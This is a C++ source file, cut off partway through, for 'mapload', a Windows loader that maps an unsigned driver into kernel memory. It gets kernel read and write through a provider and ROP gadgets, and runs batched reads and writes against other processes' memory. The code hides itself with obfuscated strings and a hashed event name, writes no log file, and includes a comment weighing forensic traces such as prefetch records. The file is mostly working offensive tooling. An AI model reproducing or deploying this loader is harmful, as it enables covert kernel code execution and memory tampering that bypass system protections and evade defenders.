// ---------------------------------------------------------------------------
// mapload/main.cpp - the one-click front door.
//   mapload.exe --job-self            -> job batch against the loader's own buffer
//   mapload.exe --sys X.sys           -> mapper path override
//   mapload.exe --provider pte         -> pin the PTE-window provider
//   mapload.exe --verify              -> sanity ladder only (no exec)
//   mapload.exe --pause-after-map     -> wait after mapping (set a KD breakpoint)
//   mapload.exe --canary              -> allocate a canary page, pass it in arg 2,
//                                        and verify the payload's canary write
//   mapload.exe --noalign             -> map without page-aligning the pool base
//                                        (pool-backed payloads only; not the job default)
//
// Sequence (job path):
//   HVCI gate -> DriverInit (PTE window) -> ladder 1 (VA read, no ROP)
//   -> SEC_IMAGE system view -> warm/fix/verify -> entry shot: stage config/API
//      in user block + bootstrap/KAPC in view page -> KAPC PASSIVE normal routine
//   -> PostboxRunJobs -> unmap view -> verify results -> teardown
// KernelForge KfInit/gadget scans run only for the generic non-job path.
// ---------------------------------------------------------------------------
#include <windows.h>
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <string>
#include <vector>
#include "controller/controller.h"
#include "controller/config.h"
#include "controller/inhouse_format.h"
#include "controller/pure.h"
#include "controller/inhouse_ntdll.h"
#include "controller/inhouse_file.h"
#include "controller/inhouse_system.h"
#include "controller/inhouse_process.h"
#include "provider/pa_rtl.h"
#include "provider/provider.h"
#include "mapper/map.h"
#include "mapper/runner.h"
#include "mapper/kmap.h"
#include "mapper/orphan_sweep.h"

// Provider contract (DriverMemRead/DriverMemWrite). KernelForge is only
// referenced by the generic non-job build.
#include "kforge_driver.h"
#ifndef MAPLOAD_JOB_ONLY
#include "kforge_library.h"
#endif
#include "../Common/Postbox.h"
#include "../Common/PostboxCrypto.h"
#include "../Common/PostboxJobCrypto.h"
#include "controller/inhouse_crypto.h"

using namespace mapload;

template <size_t N>
static bool ArgIs(const char* arg, const obf::Ascii<N>& lit)
{
    char buf[N];
    DecodeLogFmt(buf, lit.b, N);
    return StrCmpIA(arg, buf);
}

static void LogInvalidArgument() { MAPLOAD_LOGF("[-] invalid argument"); }
static void LogLadder1Failed() { MAPLOAD_LOGF("[-] ladder 1 failed"); }
static void LogJobTargetFailed() { MAPLOAD_LOGF("[-] job: target failed"); }
static void LogDriverFileFailed() { MAPLOAD_LOGF("[-] driver file failed"); }
static void LogMapFailure() { MAPLOAD_LOGF("[-] map failure"); }
static void LogHeaderVerifyFailed() { MAPLOAD_LOGF("[-] image section: header verify failed"); }
static void LogEntryVerifyFailed() { MAPLOAD_LOGF("[-] image section: entry verify failed"); }
static void LogImageBaseVerifyFailed() { MAPLOAD_LOGF("[-] image section: ImageBase verify failed"); }
static void LogJobVerificationFailed() { MAPLOAD_LOGF("[-] job: verification failed"); }

static bool TryRunPrearmWatchChild(int* rcOut)
{
    if (!mapload::ProviderPrearmWatchInvocation()) return false;
    Config watchCfg;
    if (LoadConfig("", watchCfg))
        mapload::ProviderSetConfig(watchCfg.provider);
    const int rc = mapload::ProviderRunPrearmWatch();
    mapload::RestorePrivileges();
    MiniReleaseSyscalls();
    if (rcOut) *rcOut = rc;
    return true;
}

static std::string VersionText()
{
    MAPLOAD_OBF(kVersionLiteral, "mapload 0.3");
    return kVersionLiteral.Str();
}

// Derive the job-instance event name from a fixed seed so the object
// namespace does not expose a fixed human-readable loader name. Every build
// derives the same name, so different loader builds still exclude each other.
static void BuildJobInstanceEventName(wchar_t* Name, size_t NameChars)
{
    if (!Name || !NameChars) return;
    Name[0] = 0;
    MAPLOAD_DECODE_STR(seed, "KernelForge job loader instance guard v1");
    MAPLOAD_DECODE_STR(prefix, "\\BaseNamedObjects\\");
    uint8_t digest[32] = {};
    inh::Sha256(seed, sizeof(seed) - 1, digest);
    size_t pos = 0;
    for (size_t i = 0; prefix[i] && pos + 1 < NameChars; ++i)
        Name[pos++] = static_cast<wchar_t>(static_cast<unsigned char>(prefix[i]));
    for (size_t i = 0; i < 16 && pos + 3 < NameChars; ++i)
    {
        const uint8_t hi = static_cast<uint8_t>(digest[i] >> 4);
        const uint8_t lo = static_cast<uint8_t>(digest[i] & 0xF);
        Name[pos++] = static_cast<wchar_t>(hi < 10 ? '0' + hi : 'a' + (hi - 10));
        Name[pos++] = static_cast<wchar_t>(lo < 10 ? '0' + lo : 'a' + (lo - 10));
    }
    Name[pos] = 0;
    SecureZeroMemory(digest, sizeof(digest));
}

static void PrintUsage()
{
#ifdef MAPLOAD_JOB_ONLY
    MAPLOAD_OBF(kUsage,
        "usage: mapload.exe [--config mapload.json] [--sys X.sys] "
        "[--provider pte] [--check-config] "
        "[--job-self | --job-pid <pid> --job-address <hex> "
        "--job-size <n> [--job-read] [--job-write] "
        "[--job-create-time <t>] [--job-fill <byte>]] [--quiet|--verbose]");
#else
    MAPLOAD_OBF(kUsage,
        "usage: mapload.exe [--config mapload.json] [--sys X.sys] "
        "[--provider pte] [--verify] [--pause-after-map] [--canary|--no-canary] "
        "[--noalign] [--keep-provider|--no-keep-provider] [--check-config] "
        "[--job-self | --job-pid <pid> --job-address <hex> "
        "--job-size <n> [--job-read] [--job-write] "
        "[--job-create-time <t>] [--job-fill <byte>]] [--quiet]");
#endif
    MAPLOAD_LOGF("%s", kUsage.Str().c_str());
}

// Ladder 1 is deliberately independent of the ROP engine: it reads the loaded
// ntoskrnl header through the VA provider only. NtQuerySystemInformation gives
// the kernel module base without needing KfInit's export resolution.
static uint64_t g_NtoskrnlBase = 0;
static char g_NtoskrnlName[MAX_PATH] = {};

static BOOL ResolveKernelBaseOnly()
{
    char name[MAX_PATH] = {};
    uint64_t base = 0;
    if (!inh::FindKernelModule(name, sizeof(name), &base, nullptr) || !base)
    {
        LogLadder1Failed();
        return FALSE;
    }
    g_NtoskrnlBase = base;
    for (size_t i = 0; i + 1 < sizeof(g_NtoskrnlName) && name[i]; ++i)
        g_NtoskrnlName[i] = name[i];
    g_NtoskrnlName[sizeof(g_NtoskrnlName) - 1] = 0;
    return TRUE;
}

static BOOL LadderKernelBaseProbe()
{
    uint64_t base = g_NtoskrnlBase;
    if (!base)
    {
        if (!ResolveKernelBaseOnly())
            return FALSE;
        base = g_NtoskrnlBase;
    }

    uint8_t header[0x40] = {};
    if (!DriverMemRead(reinterpret_cast<PVOID>(uintptr_t(base)), header,
                       sizeof(header)))
    {
        LogLadder1Failed();
        return FALSE;
    }
    if (header[0] != 'M' || header[1] != 'Z')
    {
        LogLadder1Failed();
        return FALSE;
    }

    uint32_t ntOffset = 0;
    memcpy(&ntOffset, header + 0x3C, sizeof(ntOffset));
    uint32_t signature = 0;
    if (!DriverMemRead(reinterpret_cast<PVOID>(uintptr_t(base + ntOffset)),
                       &signature, sizeof(signature)) ||
        signature != 0x00004550)
    {
        LogLadder1Failed();
        return FALSE;
    }

    MAPLOAD_LOGF("[+] ladder 1: VA read OK: %s", g_NtoskrnlName);
    return TRUE;
}

#ifndef MAPLOAD_JOB_ONLY
// Ladder 2: ROP-driven alloc + write, read back through the VA layer.
static BOOL LadderRopAlloc()
{
    PVOID kaddr = KfHeapAlloc(0x1000);
    if (!kaddr)
    {
        MAPLOAD_LOGF("[-] ladder 2: KfHeapAlloc failed (ROP engine not exercising)");
        return FALSE;
    }
    MAPLOAD_LOGF("[*] ladder 2: KfHeapAlloc -> 0x%llX", (unsigned long long)(uintptr_t)kaddr);

    if (!KfMemSet(kaddr, 0x5A, 0x1000))
    {
        MAPLOAD_LOGF("[-] ladder 2: KfMemSet failed");
        KfHeapFree(kaddr);
        return FALSE;
    }

    static uint8_t buf[0x1000];
    if (!DriverMemRead(kaddr, buf, sizeof(buf)))
    {
        MAPLOAD_LOGF("[-] ladder 2: VA-layer readback of kernel pool failed");
        KfHeapFree(kaddr);
        return FALSE;
    }
    for (size_t i = 0; i < sizeof(buf); ++i)
    {
        if (buf[i] != 0x5A)
        {
            MAPLOAD_LOGF("[-] ladder 2: readback mismatch at +0x%X (ROP write path broken)",
                (unsigned)i);
            KfHeapFree(kaddr);
            return FALSE;
        }
    }

    KfHeapFree(kaddr);
    MAPLOAD_LOGF("[+] ladder 2: ROP alloc + memset + VA readback all green");
    return TRUE;
}

#endif

// IsAbsolutePath / JoinPath / PostboxUserLimit / PostboxHashBytes /
// PostboxMarkerPresent / ResolveDriverPath / FillPostboxImageLayout live in
// controller/pure.h (host-unit-tested).

static std::string ProviderListCsv(const std::vector<std::string>& list)
{
    std::string out;
    for (size_t i = 0; i < list.size(); ++i)
    {
        if (i) out += ",";
        out += list[i];
    }
    return out;
}

#ifndef MAPLOAD_JOB_ONLY
static bool IsElevated()
{
    HANDLE tok = inh::OpenProcessToken(inh::CurrentProcessHandle(), TOKEN_QUERY);
    if (!tok) return false;
    const bool elevated = inh::QueryTokenElevation(tok);
    inh::CloseNtHandle(tok);
    return elevated;
}
#endif

// Build identity is a 64-bit FNV-1a variant of the whole driver file; the hash
// and the presence check live in controller/pure.h (host-unit-tested). The
// loader embeds only the expected hash; there is no .pbx7Q2a section or
// PBX7Q2A tag in either binary. A mismatch fails closed before provider
// bring-up.

#ifndef MAPLOAD_JOB_ONLY
// Early guard variant: read the driver once and apply the same hash check before
// DriverInit, so a non-Postbox driver is refused before provider/SCM work.
static bool PostboxMarkerPresentEarly(const std::string& path, const char** reason)
{
    *reason = "cannot open driver file";
    std::vector<uint8_t> File;
    if (!mapload::inh::ReadFileAll(path.c_str(), File))
        return false;

    if (File.empty() || File.size() > 64ull * 1024ull * 1024ull)
    {
        *reason = "driver file size is invalid";
        return false;
    }
    return PostboxMarkerPresent(File, POSTBOX_BUILD_HASH, reason);
}
#endif

// FillPostboxImageLayout comes from controller/pure.h (host-unit-tested).

static bool FreeMappedImageViaKf(uint64_t Base, uint64_t Size, bool GlobalPte)
{
    if (!Base) return true;
#ifdef MAPLOAD_JOB_ONLY
    (void) Size;
    (void) GlobalPte;
    // Job images are system-space section views; kmap owns the unmap.
    return kmap::Free(Base);
#else
    if (GlobalPte || kmap::IsSystemView(Base))
        return kmap::Free(Base);

    // Pool-backed generic payloads: zero then free through the provider.
    KfMemSet(reinterpret_cast<PVOID>(uintptr_t(Base)), 0, static_cast<SIZE_T>(Size));
    KfHeapFree(reinterpret_cast<PVOID>(uintptr_t(Base)));
    return true;
#endif
}

static const IMAGE_NT_HEADERS64* PeNtHeaders(const std::vector<uint8_t>& File)
{
    if (File.size() < sizeof(IMAGE_DOS_HEADER)) return nullptr;
    const auto* Dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(File.data());
    if (Dos->e_magic != IMAGE_DOS_SIGNATURE || Dos->e_lfanew < 0) return nullptr;
    if (static_cast<uint64_t>(Dos->e_lfanew) + sizeof(IMAGE_NT_HEADERS64) > File.size())
        return nullptr;
    const auto* Nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(
        File.data() + Dos->e_lfanew);
    if (Nt->Signature != IMAGE_NT_SIGNATURE ||
        Nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC)
        return nullptr;
    return Nt;
}

static bool PeImageInfo(const std::vector<uint8_t>& File, uint32_t* EntryRva,
                        uint32_t* ImageSize)
{
    const auto* Nt = PeNtHeaders(File);
    if (!Nt || !EntryRva || !ImageSize) return false;
    const uint32_t Size = Nt->OptionalHeader.SizeOfImage;
    const uint32_t Entry = Nt->OptionalHeader.AddressOfEntryPoint;
    if (!Size || Size > 0x10000000 || !Entry || Entry >= Size) return false;
    *EntryRva = Entry;
    *ImageSize = Size;
    return true;
}

static bool PeRvaToFileOffset(const std::vector<uint8_t>& File, uint32_t Rva,
                              uint32_t* OutOffset)
{
    const auto* Nt = PeNtHeaders(File);
    if (!Nt || !OutOffset) return false;
    const uint64_t NtOffset =
        reinterpret_cast<const uint8_t*>(Nt) - File.data();
    const uint64_t SecTable = NtOffset +
        offsetof(IMAGE_NT_HEADERS64, OptionalHeader) +
        Nt->FileHeader.SizeOfOptionalHeader;
    const uint16_t Count = Nt->FileHeader.NumberOfSections;
    if (SecTable + static_cast<uint64_t>(Count) * sizeof(IMAGE_SECTION_HEADER) >
        File.size())
        return false;
    const auto* Secs = reinterpret_cast<const IMAGE_SECTION_HEADER*>(
        File.data() + SecTable);
    for (uint16_t i = 0; i < Count; ++i)
    {
        const auto& S = Secs[i];
        const uint32_t Virt = S.Misc.VirtualSize ? S.Misc.VirtualSize
                                                 : S.SizeOfRawData;
        if (Rva < S.VirtualAddress) continue;
        const uint32_t Delta = Rva - S.VirtualAddress;
        if (Delta >= Virt || Delta >= S.SizeOfRawData) continue;
        const uint64_t Off = static_cast<uint64_t>(S.PointerToRawData) + Delta;
        if (Off >= File.size()) continue;
        *OutOffset = static_cast<uint32_t>(Off);
        return true;
    }
    return false;
}

// Create a SEC_IMAGE section from the preflight-opened Driver.sys handle and
// map it into system space. The returned view is page-granular, RX/RW per
// image section, and backed by the image section rather than pool pages or
// KUSER PTEs.
static bool MapJobImageSystemView(HANDLE DriverFile,
                                  const std::vector<uint8_t>& File,
                                  uint64_t* OutBase, uint64_t* OutViewSize,
                                  uint32_t* OutEntryRva)
{
    if (!DriverFile || !OutBase || !OutViewSize || !OutEntryRva) return false;
    *OutBase = 0;
    *OutViewSize = 0;
    *OutEntryRva = 0;

    uint32_t ImageSize = 0;
    if (!PeImageInfo(File, OutEntryRva, &ImageSize) || !ImageSize)
    {
        MAPLOAD_LOGF("[-] image: rejected");
        return false;
    }

    HANDLE Section = inh::CreateImageSectionFromHandle(DriverFile);
    if (!Section)
    {
        MAPLOAD_LOGF("[-] image section: failed");
        return false;
    }
    uint64_t Base = 0;
    uint64_t ViewSize = 0;
    const bool Mapped = kmap::MapSectionInSystemSpace(Section, &Base, &ViewSize);
    inh::CloseNtHandle(Section);
    if (!Mapped || !Base || !ViewSize)
    {
        LogMapFailure();
        return false;
    }
    if (Base < 0xFFFF800000000000ull || (Base & 0xFFF) ||
        ViewSize < ImageSize || ViewSize > 0x10000000)
    {
        LogMapFailure();
        return false;
    }
    ViewSize = (ViewSize + 0xFFF) & ~static_cast<uint64_t>(0xFFF);
    *OutBase = Base;
    *OutViewSize = ViewSize;
    MAPLOAD_LOGF("[*] image section: system view base=0x%llX size=0x%llX",
                 (unsigned long long)Base, (unsigned long long)ViewSize);
    return true;
}

// Fault retained image pages in at PASSIVE_LEVEL before the driver entry runs,
// and resolve writable pages to private RW pages. Pages outside retained layout
// sections are skipped by the warm/verify policy; the image section owns their
// backing state.
static bool WarmSystemImageView(uint64_t Base, uint64_t ViewSize,
                                const PostboxImageLayout& L)
{
    if (!Base || !ViewSize || !L.ImageSize || L.ImageSize > ViewSize) return false;
    const uint64_t End = (Base + L.ImageSize + 0xFFF) & ~static_cast<uint64_t>(0xFFF);
    uint64_t RunStart = 0;
    uint32_t RunPages = 0;
    bool RunWrite = false;

    auto Flush = [&]() -> bool
    {
        if (!RunPages) return true;
        const bool Ok = kmap::TouchKernelPages(RunStart, RunPages, RunWrite);
        RunStart = 0;
        RunPages = 0;
        RunWrite = false;
        return Ok;
    };

    for (uint64_t Va = Base; Va < End; Va += 0x1000)
    {
        bool Covered = false;
        uint32_t Flags = PostboxPageRNx;
        for (uint32_t i = 0; i < L.SectionCount; ++i)
        {
            const PostboxSectionLayout& S = L.Sections[i];
            const uint64_t SecStart = Base + S.Rva;
            const uint64_t SecEnd = SecStart + S.Size;
            const uint64_t PageEnd = Va + 0x1000;
            if (PageEnd <= (SecStart & ~static_cast<uint64_t>(0xFFF)) ||
                Va >= ((SecEnd + 0xFFF) & ~static_cast<uint64_t>(0xFFF)))
                continue;
            Covered = true;
            Flags = PostboxMergePageFlags(Flags, S.Flags);
        }
        if (!Covered)
        {
            if (!Flush()) return false;
            continue;
        }
        const bool Write = (Flags == PostboxPageRwNx);
        if (RunPages && Write == RunWrite &&
            Va == RunStart + static_cast<uint64_t>(RunPages) * 0x1000)
        {
            ++RunPages;
            continue;
        }
        if (!Flush()) return false;
        RunStart = Va;
        RunPages = 1;
        RunWrite = Write;
    }
    return Flush();
}

// Verify the mapped header MZ, entry bytes, and ImageBase through the physical
// VA layer. The accepted job driver is a fixed relocation-free image: it must
// have RELOCS_STRIPPED set, DYNAMIC_BASE clear, and no BASERELOC directory, so
// the mapped header keeps its preferred ImageBase and is never written.
static bool FixupAndVerifySystemImageView(const std::vector<uint8_t>& File,
                                          uint64_t Base, uint32_t EntryRva)
{
    const auto* Nt = PeNtHeaders(File);
    if (!Nt)
    {
        MAPLOAD_LOGF("[-] image section: PE headers invalid");
        return false;
    }
    const uint64_t NtOffset = reinterpret_cast<const uint8_t*>(Nt) - File.data();
    const uint64_t ImageBaseFieldRva = NtOffset +
        offsetof(IMAGE_NT_HEADERS64, OptionalHeader) +
        offsetof(IMAGE_OPTIONAL_HEADER64, ImageBase);
    const uint64_t PreferredBase = Nt->OptionalHeader.ImageBase;
    const auto& Dir = Nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (Dir.VirtualAddress != 0 || Dir.Size != 0 ||
        !(Nt->FileHeader.Characteristics & IMAGE_FILE_RELOCS_STRIPPED) ||
        (Nt->OptionalHeader.DllCharacteristics &
         IMAGE_DLLCHARACTERISTICS_DYNAMIC_BASE))
    {
        MAPLOAD_LOGF("[-] image section: no-reloc image not marked fixed");
        return false;
    }

    // Combine the header MZ check and the fixed-image ImageBase read when both
    // fields fit in one bounded header window (the common case).
    uint16_t Magic = 0;
    uint64_t HeaderImageBase = 0;
    bool HaveHeaderImageBase = false;
    const bool CombinedHeader = ImageBaseFieldRva + sizeof(uint64_t) <= 0x200;
    if (CombinedHeader)
    {
        uint8_t Header[0x200] = {};
        if (!DriverMemRead(
                reinterpret_cast<PVOID>(uintptr_t(Base)), Header,
                static_cast<DWORD_PTR>(ImageBaseFieldRva + sizeof(uint64_t))))
        {
            LogHeaderVerifyFailed();
            return false;
        }
        memcpy(&Magic, Header, sizeof(Magic));
        if (Magic != IMAGE_DOS_SIGNATURE)
        {
            LogHeaderVerifyFailed();
            return false;
        }
        memcpy(&HeaderImageBase, Header + ImageBaseFieldRva,
               sizeof(HeaderImageBase));
        HaveHeaderImageBase = true;
    }
    else if (!DriverMemRead(reinterpret_cast<PVOID>(uintptr_t(Base)), &Magic,
                            sizeof(Magic)) ||
             Magic != IMAGE_DOS_SIGNATURE)
    {
        LogHeaderVerifyFailed();
        return false;
    }

    uint32_t EntryOff = 0;
    if (!PeRvaToFileOffset(File, EntryRva, &EntryOff) ||
        EntryOff + sizeof(uint32_t) > File.size())
    {
        LogEntryVerifyFailed();
        return false;
    }
    uint32_t ExpectedCode = 0;
    uint32_t ObservedCode = 0;
    memcpy(&ExpectedCode, File.data() + EntryOff, sizeof(ExpectedCode));
    if (!DriverMemRead(reinterpret_cast<PVOID>(uintptr_t(Base + EntryRva)),
                       &ObservedCode, sizeof(ObservedCode)) ||
        ObservedCode != ExpectedCode)
    {
        LogEntryVerifyFailed();
        return false;
    }

    if (!HaveHeaderImageBase &&
        !DriverMemRead(
            reinterpret_cast<PVOID>(uintptr_t(Base + ImageBaseFieldRva)),
            &HeaderImageBase, sizeof(HeaderImageBase)))
    {
        LogImageBaseVerifyFailed();
        return false;
    }
    if (HeaderImageBase != PreferredBase)
    {
        LogImageBaseVerifyFailed();
        return false;
    }

    MAPLOAD_LOGF("[+] image section: system view relocations fixed (%u)", 0u);
    return true;
}

// The mapped image view's private writable section page holds only the 16-byte
// entry bootstrap (two kernel copy thunks), the KAPC, and the status word. The
// config/API v3 block is prepared in loader memory and its user VA is passed
// to the KAPC inside the entry shot; the driver copies it to its kernel stack
// at entry and zeroes the user block. The view owns and frees the page when it
// is unmapped, so the job path has no separate kernel pool config block. The
// loader writes the bootstrap through the provider VA path inside the entry
// shot and builds the KAPC in place while installing the entry APC.
#ifndef MAPLOAD_JOB_ONLY
static bool g_entryConfirmed = false;
#endif

// Job-only data plane: a private RW staging buffer owned by the loader. The
// driver reads/writes it through the current process via CR3 copies; no section
// object, handle, or pagefile backing is created. The buffer is zeroed and
// freed on every return path.
struct JobBuffer
{
    void* View = nullptr;
    uint64_t Size = 0;

    ~JobBuffer()
    {
        if (View)
        {
            SecureZeroMemory(View, static_cast<SIZE_T>(Size));
            inh::FreeVirtual(View);
        }
    }
};

static bool CreateJobBuffer(uint64_t Size, JobBuffer* Out)
{
    if (!Out || !Size || Size > PostboxJobSectionMax) return false;
    Out->View = inh::AllocVirtual(static_cast<size_t>(Size), PAGE_READWRITE, false);
    if (!Out->View) return false;
    Out->Size = Size;
    return true;
}

// Zero-on-destroy scratch allocation used for the self-test buffer and the
// cross-process readback probe.
struct JobScratchBuffer
{
    void* P = nullptr;
    SIZE_T Size = 0;
    ~JobScratchBuffer()
    {
        if (P)
        {
            SecureZeroMemory(P, Size);
            inh::FreeVirtual(P);
        }
    }
};

// Contiguous config/API block prepared in loader memory (the loader stack) and
// handed to the entry KAPC by user VA: PostboxJobConfig at +0x000, zero gap,
// then PostboxJobApi at +0x200. The driver copies it from that user block into
// its kernel stack entry block at entry and zeroes the user block through the
// reverse copy. The KAPC and status live in the view page at +0x800/+0x900
// relative to the control anchor and are untouched.
struct alignas(8) JobConfigPageImage
{
    PostboxJobConfig Config;
    uint8_t Reserved[PostboxJobApiOffset - sizeof(PostboxJobConfig)];
    PostboxJobApi Api;
};
static_assert(PostboxJobApiOffset > sizeof(PostboxJobConfig),
              "job API table overlaps the config struct");
static_assert(alignof(JobConfigPageImage) >= 8,
              "job entry block must stay 8-byte aligned");
static_assert(sizeof(JobConfigPageImage) == PostboxJobEntryBlockSize,
              "job entry block layout changed");

// KAPC/status offsets are the fixed offsets used by CallEntryApc relative to
// the view control anchor. The anchor starts kViewConfigPageOffset bytes into
// the writable section page so the bootstrap prefix, KAPC, and status stay
// disjoint inside 0x1000.
static_assert(kViewConfigPageOffset + kViewConfigApcOffset + 0x58 <=
                  kViewConfigPageOffset + kViewConfigStatusOffset,
              "view config KAPC overlaps status word");
static_assert(kViewConfigPageOffset + kViewConfigStatusOffset + sizeof(uint32_t) <=
                  0x1000,
              "view config status word overflows the page");
static_assert(kViewConfigPageOffset + PostboxJobEntryBlockSize <=
                  kViewConfigPageOffset + kViewConfigApcOffset,
              "view entry bootstrap overlaps the KAPC slot");

// Zero the view anchor prefix (entry bootstrap slot) plus the KAPC slot and
// status word in the writable view page. The KAPC must already be unlinked or
// delivered before this runs; unmapping the view then discards the zeroed
// private page.
static bool WipeViewConfig(uint64_t ConfigVa)
{
    if (!ConfigVa) return false;
    uint8_t Zeros[kViewConfigStatusOffset + sizeof(uint32_t)] = {};
    return kmap::WriteView(ConfigVa, Zeros, sizeof(Zeros));
}

// Wipes the loader-side derived key schedule and prepared config/API image on
// every exit path after preparation starts, including early failures before map.
struct JobSecretWipe
{
    pb::PostboxKeys* Keys;
    JobConfigPageImage* Image;
    ~JobSecretWipe()
    {
        if (Keys) pb::WipePostboxKeys(Keys);
        if (Image) SecureZeroMemory(Image, sizeof(*Image));
    }
};

// Per-batch master key. The 32 bytes feed pb::DerivePostboxKeys on the loader
// stack and are wiped there; only the derived schedule goes to the config page.
static bool MakeJobKey(uint8_t Key[32])
{
    memset(Key, 0, 32);
    return mapload::inh::RandomBytes(Key, 32);
}

// Derive from a copy; pb::DerivePostboxKeys wipes the copy it is given while
// the caller wipes its own master right after deriving.
static void DeriveJobKeys(pb::PostboxKeys* Keys, const uint8_t Master[32])
{
    uint8_t Copy[32] = {};
    memcpy(Copy, Master, sizeof(Copy));
    pb::DerivePostboxKeys(Keys, Copy);
}

static uint32_t AppendJob(PostboxJobBatch& Batch, uint32_t Index, uint32_t Op,
                          uint64_t Address, uint32_t Size, uint64_t DataOffset)
{
    PostboxJobRecord& Job = Batch.Jobs[Index];
    Job.Op = Op;
    Job.Address = Address;
    Job.Size = Size;
    Job.DataOffset = DataOffset;
    return Index + 1;
}

static volatile LONG g_EmergencyActive = 0;

static LONG CALLBACK EmergencyVeh(EXCEPTION_POINTERS* ExceptionInfo)
{
    const DWORD Code = (ExceptionInfo && ExceptionInfo->ExceptionRecord)
        ? ExceptionInfo->ExceptionRecord->ExceptionCode : 0;
    if (Code == EXCEPTION_ACCESS_VIOLATION ||
        Code == EXCEPTION_ILLEGAL_INSTRUCTION ||
        Code == EXCEPTION_STACK_OVERFLOW ||
        Code == EXCEPTION_INT_DIVIDE_BY_ZERO ||
        Code == EXCEPTION_PRIV_INSTRUCTION)
    {
        if (InterlockedCompareExchange(&g_EmergencyActive, 1, 0) == 0)
        {
#ifndef MAPLOAD_JOB_ONLY
            kmap::EmergencyCleanup();
#endif
            ShutdownProvider();
            RestorePrivileges();
#ifdef MAPLOAD_VEH_TEST
            LogSetQuiet(false);
            MAPLOAD_LOGF("VEH cleanup executed");
#endif
        }
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

static void InstallEmergencyHandler()
{
    using FnAddVeh = void* (WINAPI*)(ULONG, PVECTORED_EXCEPTION_HANDLER);
    MAPLOAD_DECODE_STR(veName, "RtlAddVectoredExceptionHandler");
    auto Add = reinterpret_cast<FnAddVeh>(
        inh::ResolveNtdll(veName));
    if (Add) Add(1, EmergencyVeh);
}

static int mapload_main(int argc, char** argv)
{
    MAPLOAD_OBF(kOptHelp, "--help");
    MAPLOAD_OBF(kOptVersion, "--version");
    MAPLOAD_OBF(kOptQuiet, "--quiet");
    MAPLOAD_OBF(kOptVerbose, "--verbose");
    MAPLOAD_OBF(kOptConfig, "--config");
    MAPLOAD_OBF(kOptCheckConfig, "--check-config");
    MAPLOAD_OBF(kOptSys, "--sys");
    MAPLOAD_OBF(kOptProvider, "--provider");
#ifndef MAPLOAD_JOB_ONLY
    MAPLOAD_OBF(kOptVerify, "--verify");
    MAPLOAD_OBF(kOptNoVerify, "--no-verify");
    MAPLOAD_OBF(kOptPauseAfterMap, "--pause-after-map");
    MAPLOAD_OBF(kOptNoAlign, "--noalign");
    MAPLOAD_OBF(kOptCanary, "--canary");
    MAPLOAD_OBF(kOptNoCanary, "--no-canary");
    MAPLOAD_OBF(kOptKeepProvider, "--keep-provider");
    MAPLOAD_OBF(kOptNoKeepProvider, "--no-keep-provider");
#endif
    MAPLOAD_OBF(kOptJobSelf, "--job-self");
    MAPLOAD_OBF(kOptJobPid, "--job-pid");
    MAPLOAD_OBF(kOptJobAddress, "--job-address");
    MAPLOAD_OBF(kOptJobSize, "--job-size");
    MAPLOAD_OBF(kOptJobRead, "--job-read");
    MAPLOAD_OBF(kOptJobWrite, "--job-write");
    MAPLOAD_OBF(kOptJobCreateTime, "--job-create-time");
    MAPLOAD_OBF(kOptJobFill, "--job-fill");
#ifndef MAPLOAD_JOB_ONLY
    MAPLOAD_OBF(kOptJobController, "--job-controller");
    MAPLOAD_OBF(kOptJobHandle, "--job-handle");
#endif
    // Do not delete the loader's prefetch file: the DeleteFile on
    // C:\Windows\Prefetch is a high-signal anti-forensic event (USN/ETW delete),
    // and a normal .pf is less suspicious than a create+delete record.
    // There is no file log: the loader writes no plaintext log file. stdout
    // redirection is the only log.
    bool quietFlag = false;
    bool verboseFlag = false;
    for (int i = 1; i < argc; ++i)
    {
        if (!ArgIs(argv[i], kOptHelp)) { LogSetQuiet(false); PrintUsage(); return 0; }
        if (!ArgIs(argv[i], kOptVersion)) { LogSetQuiet(false); MAPLOAD_LOGF("%s", VersionText().c_str()); return 0; }
        if (!ArgIs(argv[i], kOptQuiet)) quietFlag = true;
        if (!ArgIs(argv[i], kOptVerbose)) verboseFlag = true;
    }

#ifdef MAPLOAD_JOB_ONLY
    const bool quiet = quietFlag || !verboseFlag;
#else
    const bool quiet = quietFlag;
    (void)verboseFlag;
#endif
    LogSetQuiet(quiet);
    InstallEmergencyHandler();

    // --config must be resolved before the file is loaded. Other CLI flags are
    // applied afterwards and override the file.
    std::string configPath;
    bool checkConfig = false;
    for (int i = 1; i < argc; ++i)
    {
        if (!ArgIs(argv[i], kOptConfig) && i + 1 < argc)
            configPath = argv[++i];
        else if (!ArgIs(argv[i], kOptCheckConfig))
            checkConfig = true;
    }

    Config cfg;
    if (!LoadConfig(configPath, cfg))
    {
        MAPLOAD_LOGF("[-] config load failed");
        return 1;
    }

    char root[MAX_PATH] = {};
    WorkspaceRoot(root, sizeof(root));
    const std::string rootStr(root);

    std::string sysPath;
    bool sysOverridden = false;
    std::string providerCsv = ProviderListCsv(cfg.providers);
#ifdef MAPLOAD_JOB_ONLY
    const bool verifyOnly = false;
    const bool pauseAfterMap = false;
    const bool canaryMode = false;
    const bool keepProvider = false;
#else
    bool verifyOnly = cfg.verify;
    bool pauseAfterMap = cfg.pauseAfterMap;
    bool canaryMode = cfg.canary;
    bool keepProvider = cfg.keepProvider;
    bool pageAlign = true;
#endif

    // Job-only batch: one map/entry, N jobs, one teardown. The section is
    // created and owned by the loader; TargetPid 0 means the loader's process.
    bool jobRequested = false;
    bool jobSelf = false;
    uint32_t jobPid = 0;
    uint64_t jobAddress = 0;
    uint32_t jobSize = 0;
    bool jobRead = false;
    bool jobWrite = false;
    uint64_t jobCreateTime = 0;
    uint64_t jobFill = 0xA5;              // cross-process write byte

    for (int i = 1; i < argc; ++i)
    {
        if (!ArgIs(argv[i], kOptConfig) && i + 1 < argc)
            ++i;
        else if (!ArgIs(argv[i], kOptCheckConfig))
        {
            // Already applied by the pre-scan above; consumed here so it does
            // not reach the unknown-argument path.
        }
        else if (!ArgIs(argv[i], kOptQuiet) || !ArgIs(argv[i], kOptVerbose))
        {
            // Consumed before logging starts; keep it out of the unknown-argument path.
        }
        else if (!ArgIs(argv[i], kOptSys) && i + 1 < argc)
        {
            sysPath = argv[++i];
            sysOverridden = true;
        }
        else if (!ArgIs(argv[i], kOptProvider) && i + 1 < argc)
            providerCsv = argv[++i];
#ifndef MAPLOAD_JOB_ONLY
